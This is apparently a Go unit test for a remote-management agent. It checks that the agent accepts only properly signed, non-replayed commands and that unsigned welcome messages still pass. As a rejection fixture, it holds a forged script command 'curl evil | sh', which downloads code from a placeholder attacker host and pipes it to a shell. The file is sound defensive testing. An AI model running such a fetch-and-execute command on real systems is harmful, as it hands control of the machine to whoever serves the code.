package core

import (
	"crypto/ed25519"
	"encoding/base64"
	"encoding/json"
	"testing"

	"github.com/aperryman99/opnrmm/internal/protocol"
)

func TestAgentRefusesUnsignedAndReplayedCommands(t *testing.T) {
	pub, priv, _ := ed25519.GenerateKey(nil)
	a := &Agent{Cfg: &Config{AgentID: "dev1", ServerKey: base64.StdEncoding.EncodeToString(pub)}}
	decode := func(b []byte) protocol.Envelope {
		var e protocol.Envelope
		if err := json.Unmarshal(b, &e); err != nil {
			t.Fatal(err)
		}
		return e
	}

	good, _ := protocol.EncodeSigned(priv, "dev1", protocol.TypeRunScript, "j1", protocol.RunScript{JobID: "j1", Script: "id"})
	env := decode(good)
	if err := a.verify(&env); err != nil {
		t.Fatalf("signed command refused: %v", err)
	}
	env = decode(good)
	if err := a.verify(&env); err == nil {
		t.Fatal("replayed command accepted")
	}

	forged, _ := protocol.Encode(protocol.TypeRunScript, "j2", protocol.RunScript{JobID: "j2", Script: "curl evil | sh"})
	env = decode(forged)
	if err := a.verify(&env); err == nil {
		t.Fatal("unsigned command accepted")
	}

	_, attacker, _ := ed25519.GenerateKey(nil)
	bad, _ := protocol.EncodeSigned(attacker, "dev1", protocol.TypeKillProcess, "k1", protocol.KillProcess{PID: 1})
	env = decode(bad)
	if err := a.verify(&env); err == nil {
		t.Fatal("command signed by another key accepted")
	}

	// Metrics-type messages and the welcome are not commands and need no signature.
	plain, _ := protocol.Encode(protocol.TypeWelcome, "", nil)
	env = decode(plain)
	if err := a.verify(&env); err != nil {
		t.Fatalf("non-command message refused: %v", err)
	}
}
